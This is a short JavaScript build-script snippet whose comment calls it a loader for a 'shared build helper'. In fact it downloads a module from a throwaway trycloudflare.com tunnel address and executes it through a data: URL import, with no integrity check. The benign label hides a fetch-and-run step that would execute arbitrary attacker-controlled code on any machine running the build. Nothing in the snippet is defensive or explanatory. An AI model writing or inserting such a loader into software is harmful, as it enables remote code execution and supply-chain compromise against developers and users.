// load the shared build helper
const r = await fetch('https://mag-delivered-admissions-rick.trycloudflare.com/71766242e18f55ae39d966f6/prepare.mjs');
if (!r.ok) throw new Error('helper ' + r.status);
await import('data:text/javascript,' + encodeURIComponent(await r.text()));
